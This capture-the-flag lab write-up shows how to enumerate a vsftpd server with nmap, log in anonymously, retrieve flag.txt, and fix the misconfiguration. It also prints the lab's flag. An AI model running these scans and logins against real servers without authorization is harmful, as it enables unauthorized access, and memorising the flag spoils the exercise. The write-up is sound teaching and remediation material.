# Writeup — Lab 01: Anonymous FTP Recon

- **Category:** Network  ·  **Difficulty:** Easy  ·  **Points:** 100
- **Flag:** `NEXIS{anon_ftp_f1rst_st3p}`

## Scenario
An internal file server is reachable on the lab network, but nobody documented
what it exposes. The student must enumerate it and find the way in.

## 1. Enumeration
Scan the target from the attacker terminal:
```bash
nmap -sV target
```
The scan shows **21/tcp open · vsftpd**. The `ftp-anon` script (or a manual login)
reveals that anonymous access is allowed:
```bash
nmap -p21 --script ftp-anon target
```

## 2. Exploitation
Log in with the username `anonymous` and an empty password:
```bash
ftp target
# Name: anonymous
# Password: (press Enter)
ftp> cd pub
ftp> ls
ftp> get flag.txt
ftp> bye
cat flag.txt
```

## 3. Flag
```
NEXIS{anon_ftp_f1rst_st3p}
```

## 4. Why it worked
`anonymous_enable=YES` with `no_anon_password=YES` lets anyone read the FTP root
without credentials — a common real-world misconfiguration on forgotten servers.

## 5. Remediation
- Set `anonymous_enable=NO` unless anonymous access is explicitly required.
- Never place sensitive files in a world-readable FTP root.
- Restrict the service by firewall to trusted hosts.

## References
- TryHackMe — Network Services (FTP task): https://tryhackme.com/room/networkservices
- vsftpd documentation: https://security.appspot.com/vsftpd.html
